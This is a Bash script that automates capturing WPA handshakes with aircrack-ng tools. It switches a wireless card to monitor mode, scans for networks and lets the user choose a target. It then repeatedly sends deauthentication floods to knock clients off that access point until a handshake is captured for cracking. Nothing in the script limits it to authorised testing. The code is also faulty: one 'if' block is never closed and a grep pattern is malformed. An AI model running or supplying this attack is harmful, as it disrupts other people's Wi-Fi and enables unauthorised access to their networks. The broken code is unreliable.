#!/usr/bin/bash


#1 - Check Wlan0 - Wireless NIC

iwconfig > iwconfig_output.txt

#cat iwconfig_output.txt

#cat iwconfig_output.txt

if grep -q "wlan0" "iwconfig_output.txt"; then 
	echo "Wireless adapter found"
else
	echo "No Wireless NIC Detected Re-insert"
	echo -n "Termination in 3"
	sleep 0.3
	echo -n "."
	sleep 0.3
	echo -n "."
	sleep 0.3
	echo -n "."

        echo -n "2"
        sleep 0.3
        echo -n "."
        sleep 0.3
        echo -n "."
        sleep 0.3
        echo -n "."

	echo -n "1"
        sleep 0.3
        echo -n "."
        sleep 0.3
        echo -n "."
        sleep 0.3
        echo "."

	echo -n "Goodbye "
	sleep 0.4
	echo ":)"

	exit 0
fi

rm iwconfig_output.txt

echo "##############################################"
echo "##############################################"
echo "##############################################"


#2 - Kill Unwanted Processes

sudo airmon-ng check kill

echo "##############################################"
echo "##############################################"
echo "##############################################"


#3 - Change State to Monitor

sudo airmon-ng start wlan0


#Check State Monitor

iwconfig > iwconfigMon_output.txt

#cat iwconfig_output.txt

#cat iwconfig_output.txt

if grep -q "wlan0mon" "iwconfigMon_output.txt"; then 
        echo "Wlan0 Successfully put into MONITOR mode"
else
        echo "FAILURE (#3) state change to MONITOR"
        echo -n "Termination in 3"
        sleep 0.3
        echo -n "."
        sleep 0.3
        echo -n "."
        sleep 0.3
        echo -n "."

        echo -n "2"
        sleep 0.3
        echo -n "."
        sleep 0.3
        echo -n "."
        sleep 0.3
        echo -n "."

        echo -n "1"
        sleep 0.3
        echo -n "."
        sleep 0.3
        echo -n "."
        sleep 0.3
        echo "."

        echo -n "Goodbye "
        sleep 0.4
        echo ":)"

        exit 0
fi

rm iwconfigMon_output.txt

echo "##############################################"
echo "##############################################"
echo "##############################################"


# 4 - Examine MAC + Channel


echo "How long do YOU want to scan for :"
read SleepnScan
echo "##############################################"
echo "##############################################"
echo "##############################################"
echo "##############################################"


echo "Press Ctrl + C to continue"
sudo airodump-ng wlan0mon > airodump_ChannelnMac.txt


#Using a while loop - Countdown
while [ $SleepnScan -gt 0 ]; do
	echo "$SleepnScan"
	sleep 1
	((SleepnScan--))
done

echo "Examination COMPLETE"

echo "RESULTS:"

#cat airodump_ChannelnMac.txt


#Check file exists

file_to_read="airodump_ChannelnMac.txt"

if [ ! -e "$file_to_read" ]; then
	echo "Error: The file '$file_to_read' does not exist."
	exit 1
fi

count_line=1
while IFS= read -r line; do
	#num_line="$count_line,		$line"
	#echo "$num_line" > tempDetails.txt
	#((count_line += 1))
	#echo $line
	val_line="$count_line\t$line"
	echo -e "$val_line" >> tempDetails.txt
	((count_line += 1))


done < "$file_to_read"
#This point is solved :)


cat tempDetails.txt
sleep 5


#Search Based Off Number 

echo "Give me the number of the Wifi ID:"
read wifiID



file_to_read="tempDetails.txt"

if [ ! -e "$file_to_read" ]; then
	echo "Error: The file '$file_to_read' does not exist."
	exit 1
fi

while IFS= read -r line; do
	#$line is what you need
	
	#Save Internal Field Seperator
	oldIFS=$IFS

	# Set IFS delimeter
	IFS=" "
	
	#use read to split into variables
	read wifiId BSSID PWR Beacons Data Hash CH MB ENC CIPHER AUTH ESSID <<< "$line"

	IFS=$oldIFS
	
	true_ID=$wifiId
	
	


	if [[ "$wifiId" == *"$wifiID"* ]]; then
                echo "<<<<<<<<<<<<<<<<<<<<<<------------------------------------------------------------------------------------------------------------------>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>"
                hold_BSSID=$BSSID
                hold_PWR=$PWR
                hold_Beacons=$Beacons
                hold_Data=$Data
                hold_Hash=$Hash
                hold_CH=$CH
                hold_MB=$MB
                hold_ENC=$ENC
                hold_CIPHER=$CIPHER
                hold_AUTH=$AUTH
                hold_ESSID=$ESSID
		
		#Test print
        	echo "WifiID: $wifiId"
        	echo "BSSID: $BSSID"
        	echo "PWR: $PWR"
        	echo "Beacons: $Beacons"
        	echo "Data: $Data"
        	echo "Hash: $Hash"
        	echo "CH: $CH"
        	echo "MB: $MB"
        	echo "ENC: $ENC"
        	echo "CIPHER: $CIPHER"
        	echo "AUTH: $AUTH"
        	echo "ESSID: $ESSID"

        else
                echo "NOT the WIFIID VALID ADDR "
        fi


	#Test print
	#echo "WifiID: $wifiId"
	#echo "BSSID: $BSSID"
	#echo "PWR: $PWR"
	#echo "Beacons: $Beacons"
	#echo "Data: $Data"
	#echo "Hash: $Hash"
	#echo "CH: $CH"
	#echo "MB: $MB"
	#echo "ENC: $ENC"
	#echo "CIPHER: $CIPHER"
	#echo "AUTH: $AUTH"
	#echo "ESSID: $ESSID"

	echo "*******************************"
	echo "*******************************"

	
	
done < "$file_to_read"

rm tempDetails.txt #It's TIMEEEEEEEEEEE !!!!!!!!!!! - Certified 999_jah

#echo "Test Print ************"
#echo $hold_BSSID
#echo $hold_ESSID

sleep 5

echo "##############################################"
echo "##############################################"
echo "##############################################"

# 5 - Deauth -- Seems out of place but for && Exec

#deauth_command="sudo aireplay-ng --deauth 0 -a $hold_BSSID wlan0mon"

#Opens in new tab to execute deauth_command
#gnome-terminal --tab -- bash -c "$deauth_command; exec bash"


# Test break down

#Take file name 
echo "Give me a name for the file to store to pcap Handshake for $hold_ESSID:"
read file_pcap

echo "%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%"
echo "Press Ctrl + C to Continue"
echo "%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%"

#Execute Capture

do_Cap() {
	sudo airodump-ng -w $file_pcap -c $hold_CH --bssid $hold_BSSID wlan0mon > GimmeAHandshake.txt
	sleep 1
}

do_DOS() {
	sudo aireplay-ng --deauth 10 -a $hold_BSSID wlan0mon
}


touch GimmeAHandshake.txt

Naughty_C=0
while ! grep -q *"WPA handshake: $hold_BSSID"* "GimmeAHandshake.txt"; do
	do_Cap 
	echo "doing Cap"
	sleep 3


	do_DOS
	echo "doing DOS"
	sleep 3
	
        Naughty_C=$((Naughty_C + 1))
	echo "Naughty Naughty $Naughty_C"
	sleep 2

	echo "%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%"
	sleep 1
	echo "%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%"
	sleep 0.8
	echo "%%%%%%%%%%%%%%%%             PRESS CTRL + C TO CONTINUE             %%%%%%%%%%%%%%%%"
	sleep 0.6
	echo "%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%"
	sleep 0.4
	echo "%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%%"

done

echo "OwHHHH CWAP...... WE GETTING OWESTED"
echo "Jah just gave me a Handshake"


echo "Let's take a moment to thank AOT"
sleep 40


# Attempt Crack WPA

echo "Would you like to observe the WPA Wireshark file (yes or y))"
read sharkie

if [[ "$sharkie" == "yes" || "$sharkie" == "y" ]]; then
	echo "Displaying WPA file $file_pcap"
	cat $file_pcap.cap


#? - Revert Monitor mode to null

echo -n "Changing state MONITOR -"
sleep 0.5
echo -n "> "
sleep 0.5

echo -n "N"
sleep 0.6
echo -n "U"
sleep 0.5
echo -n "L"
sleep 0.4
echo -n "L"
sleep 0.3
echo -n ":"
sleep 0.25
echo -n ")"
sleep 0.15
echo -n ")"

echo ""
echo "##########	TERMINATED	##########"

sudo airmon-ng stop wlan0mon

echo "##############################################"
echo "##############################################"
echo "##############################################"


#? + 1 - Check MONITOR reverted


iwconfig > iwconfig2_output.txt


if grep -q "wlan0" "iwconfig2_output.txt"; then 
        echo "Wireless adapter state SUCCESSFULLY changed to NULL"
else
        echo "No Wireless NIC NOT changed"
        echo -n "Termination in 3"
        sleep 0.3
        echo -n "."
        sleep 0.3
        echo -n "."
        sleep 0.3
        echo -n "."

        echo -n "2"
        sleep 0.3
        echo -n "."
        sleep 0.3
        echo -n "."
        sleep 0.3
        echo -n "."

        echo -n "1"
        sleep 0.3
        echo -n "."
        sleep 0.3
        echo -n "."
        sleep 0.3
        echo "."

        echo -n "AUTOMATION ERROR: Try running $'sudo airmon-ng stop wlan0mon'"
        sleep 0.4
        echo ":)"

        exit 0
fi

rm iwconfig2_output.txt

echo "##############################################"
echo "##############################################"
echo "##############################################"

